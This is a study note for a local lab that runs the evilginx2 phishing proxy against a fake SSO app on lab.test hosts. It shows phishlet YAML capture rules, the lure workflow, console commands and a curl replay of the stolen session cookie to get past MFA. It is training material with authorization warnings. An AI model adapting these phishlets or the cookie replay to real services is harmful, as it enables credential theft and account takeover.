---
title: Evilginx
type: note
permalink: oscp/techniques/misc/evilginx/evilginx
---

# Evilginx lab — local, self-contained

This folder contains a practice setup for [evilginx2](https://github.com/kgretzky/evilginx2)
that runs entirely on loopback. Evilginx is an adversary-in-the-middle (AitM)
phishing framework: it proxies a real login page, captures the username,
password and session cookies, then lets you replay the cookies to bypass
password **and** MFA.

> **Scope and rules**
>
> The lab targets a throwaway identity provider (`lab/target/app.py`) on
> `*.lab.test`, using a phishlet written for exactly that app. It deliberately
> contains no phishlets for real services.
>
> Evilginx should only be used in penetration tests with **written permission**
> from the parties being phished. Running it against accounts or services you
> do not own, or sending lure links to other people, is a crime in most
> jurisdictions. Treat everything here as a local classroom experiment and
> keep it on `lab.test`.

---

## What you will observe

```
browser -> https://www.phish.lab.test (evilginx, self-signed cert)
              |  rewrites links + captures POST fields and Set-Cookie
              v
           https://target.lab.test (fake SSO app, HttpOnly session cookie)
```

1. A lure URL creates a visitor session inside evilginx.
2. Evilginx fetches the real login page from the origin and serves it under
   the phishing hostname, rewriting absolute origin URLs in the body.
3. The victim submits the form to the phishing host; evilginx forwards it,
   records the credentials, and records the `Set-Cookie: session=...` header.
4. Evilginx shows the captured data with the `sessions` command.
5. The stolen cookie can be replayed directly against the origin, which
   returns the protected page. HttpOnly does not help — the cookie was stolen
   from the response header, not from JavaScript.

The fake account is `alice@lab.test` / `hunter2`.

---

## Layout

| Path | Purpose |
|---|---|
| `evilginx2/` | upstream clone (community edition 3.3.0), vendored deps |
| `toolchain/go/` | local Go toolchain used to build the binary |
| `lab/phishlets/lab.yaml` | phishlet for the fake app (host mapping, filters, capture rules) |
| `lab/evilginx/config.json` | evilginx config: `phish.lab.test`, bind `127.0.0.1`, self-signed certs |
| `lab/target/app.py` | fake SSO origin, `https://target.lab.test` on `127.0.0.2:443` |
| `lab/run-target.sh` | starts the fake origin |
| `lab/run-evilginx.sh` | builds if needed, starts evilginx (adds lab hostnames in a private mount namespace if needed) |
| `lab/demo.sh` | drives a full login through the proxy and replays the cookie |
| `lab/add-hosts.sh` | optional: append `lab/hosts` to `/etc/hosts` with sudo |
| `lab/hosts` | the two hostname mappings |

---

## Quick start

Open two terminals in this folder.

```bash
# terminal A — fake origin
./lab/run-target.sh
# [target] listening on https://127.0.0.2:443
```

```bash
# terminal B — evilginx
./lab/run-evilginx.sh
```

`run-evilginx.sh` looks after hostname resolution:

* if `www.phish.lab.test` and `target.lab.test` already resolve, it runs
  evilginx directly;
* otherwise it runs evilginx inside a private mount namespace with
  `lab/hosts` bind-mounted over `/etc/hosts` (needs unprivileged user
  namespaces, common on Linux);
* if that is unavailable too, run `./lab/add-hosts.sh` once (uses sudo).

At the evilginx prompt, create a lure:

```
lures create lab
lures
```

You should see something like:

```
| 0 | lab |  | /yOSFJsxx | ... |
```

Now run the demo in a third terminal:

```bash
./lab/demo.sh
```

It opens the lure URL, shows the rewritten login page, submits the
credentials, browses `/dashboard` and `/api/me`, then replays the captured
cookie straight against `target.lab.test`.

Back in the evilginx console:

```
sessions
sessions <id>
```

You will see the username, password and the captured cookie JSON, for example:

```
[ cookies ]
[{"path":"/","domain":"target.lab.test","value":"...","name":"session",
  "httpOnly":true,"hostOnly":true}]
```

### Browser instead of curl

Add the hosts entries (`./lab/add-hosts.sh`), then open the lure URL shown by
`lures get-url 0` in a Chromium-based browser. Because developer mode uses
self-signed certificates, start the browser with:

```bash
chromium --ignore-certificate-errors \
  --host-resolver-rules="MAP *.lab.test 127.0.0.1" \
  "https://www.phish.lab.test/<lure-path>"
```

(`--host-resolver-rules` replaces the hosts file for that browser process.)

---

## Why the lure matters

Evilginx only proxies requests that belong to a visitor session. A direct hit
on `https://www.phish.lab.test/login` is treated as an *unauthorized request*
and redirected to `unauth_url` — in the console you will see:

```
[war] [lab] unauthorized request: https://www.phish.lab.test/login
```

The lure URL seeds a session cookie and redirects to the phishlet's login
path. In real campaigns this is the link that gets sent to the victim.

The default `blacklist` mode is `unauth`: after repeated unauthorized requests
evilginx starts blocking the source IP for a while. `blacklist noadd` or
`blacklist off` changes that; `blacklist` shows the current mode and stats.

---

## Console cheat sheet

| Command | What it does |
|---|---|
| `config` | show domain, external/bind IP, HTTPS/DNS ports, autocert |
| `phishlets` | list phishlets and enabled status |
| `phishlets get-hosts lab` | show the hostnames you need in DNS/hosts |
| `lures create lab` | create a lure for the phishlet |
| `lures get-url 0` | print the full lure URL |
| `lures edit 0 hostname <name>` | use `<name>.phish.lab.test` as lure host |
| `sessions` | list captured sessions |
| `sessions <id>` | show credentials, URL, user-agent and cookies |
| `sessions delete <id>` | delete one session (`sessions delete all` clears them) |
| `blacklist` | show mode and counters |
| `test-certs` | re-check/renew certificates |
| `help` | command list |

---

## How the phishlet works

`lab/phishlets/lab.yaml` is small on purpose:

```yaml
proxy_hosts:
  - {phish_sub: 'www', orig_sub: 'target', domain: 'lab.test',
     session: true, is_landing: true, auto_filter: true}
```

* `phish_sub` + site hostname (`phish.lab.test`) → the host the victim sees:
  `www.phish.lab.test`.
* `orig_sub` + `domain` → the origin: `target.lab.test`.
* `session: true` makes evilginx track cookies for this host.
* `is_landing: true` marks the landing proxy host.

`sub_filters` rewrite the origin hostname out of response bodies. Evilginx's
`auto_filter` only rewrites hostnames whose TLD is on its hard-coded list
(`com`, `net`, `xyz`, ...); `.test` is not on that list, so the lab does the
replacement explicitly:

```yaml
sub_filters:
  - {triggers_on: 'target.lab.test', orig_sub: 'target', domain: 'lab.test',
     search: 'https://target\.lab\.test', replace: 'https://{hostname}',
     mimes: ['text/html', 'application/json']}
```

`auth_tokens` names the cookies worth stealing. The fake app sets a host-only
cookie, so evilginx records it under the exact origin hostname:

```yaml
auth_tokens:
  - domain: 'target.lab.test'
    keys: ['session']
```

`credentials` maps the POST field names to the username/password fields:

```yaml
credentials:
  username: { key: 'email',    search: '(.*)', type: 'post' }
  password: { key: 'password', search: '(.*)', type: 'post' }
```

`login` is the origin login URL, used to build lure redirects and to validate
the phishlet:

```yaml
login:
  domain: 'target.lab.test'
  path: '/login'
```

When the phishlet is enabled, evilginx adds all of its phish hostnames to the
active host set and (outside developer mode) would obtain certificates for
them.

---

## Exercises

1. **Watch the capture live.** Keep the evilginx console visible while
   `demo.sh` runs. You should see the username, password and
   `all authorization tokens intercepted!`.
2. **Break the filter.** Comment out `sub_filters` and repeat step 1 of the
   demo: `https://target.lab.test/help` leaks into the HTML. Re-enable it.
3. **Change the phishing host.** Set `phish_sub: 'login'` in the phishlet,
   restart evilginx, update the host entry, and use
   `https://login.phish.lab.test/...`. Note how the phishlet hostname and
   proxy host combine.
4. **Inspect the database.** With evilginx running:
   `python3 -c "import sqlite3;print(sqlite3.connect('lab/evilginx/data.db').execute('select name from sqlite_master').fetchall())"`
   and look at the sessions/token tables.
5. **Replay by hand.** Run `sessions <id>`, copy the `session` value, then:
   ```bash
   curl -sk --resolve target.lab.test:443:127.0.0.2 \
     -b 'session=<value>' https://target.lab.test/dashboard
   ```
   You get the protected page without the password. That is the bypass.
6. **Add a second user.** Edit `USERNAME`/`PASSWORD` in `lab/target/app.py`,
   restart the target, and confirm new credentials show up as a new session.
7. **Try lure metadata.** `lures edit 0 og_title "Acme Lab"` and
   `lures get-url 0`; look at what evilginx injects into the page.
8. **See the TLD limitation.** Temporarily switch the lab to `lab.xyz`
   (phishlet, config, hosts) and remove the sub_filter: `auto_filter` will now
   rewrite the origin URLs on its own.

---

## Troubleshooting

* **`unauthorized request` in the log** — you opened the phishing host
  directly. Use a lure URL (`lures create lab`, `lures get-url 0`).
* **`Failed to start nameserver`** — something else owns UDP 53 (e.g.
  `systemd-resolved`). Change `general.dns_port` in
  `lab/evilginx/config.json`; the lab does not need evilginx's DNS server
  because it uses the hosts file / private namespace.
* **`bind: permission denied`** — ports 443/53 are privileged on most
  systems. Either run the scripts with `sudo`, or lower
  `net.ipv4.ip_unprivileged_port_start` (e.g. `sudo sysctl -w
  net.ipv4.ip_unprivileged_port_start=443`). Evilginx's outbound connection
  to the origin is always port 443, so the fake origin must be on 443.
* **Certificate warnings** — expected: `-developer` mode generates
  self-signed certificates. `curl -k`, or a browser flag as shown above.
* **`sessions` is empty** — the visitor never had a valid evilginx session
  (use the lure), or the `auth_tokens` domain does not match where the cookie
  was captured. Check the `[cookies]` block in `sessions <id>`.
* **Port 443 already in use** — stop the other listener. A local nginx or
  another evilginx instance is the usual culprit.
* **Reset everything** — stop both processes, then:
  ```bash
  rm -rf lab/evilginx/data.db lab/evilginx/crt lab/target/certs
  ```
  and delete the lure if you no longer want it (`lures delete 0`), or edit
  `lab/evilginx/config.json` to remove the `lures` array.

---

## Going further (legitimately)

* Upstream docs: <https://help.evilginx.com>
* Source and release notes: <https://github.com/kgretzky/evilginx2>
* The author's write-ups on how reverse-proxy phishing and token theft work
  are linked from the upstream README.

A real engagement needs written authorization, infrastructure you control, a
public domain and valid TLS certificates, plus a phishlet for the specific
target. None of that is in scope for this local lab — and none of it is
something to try without explicit permission.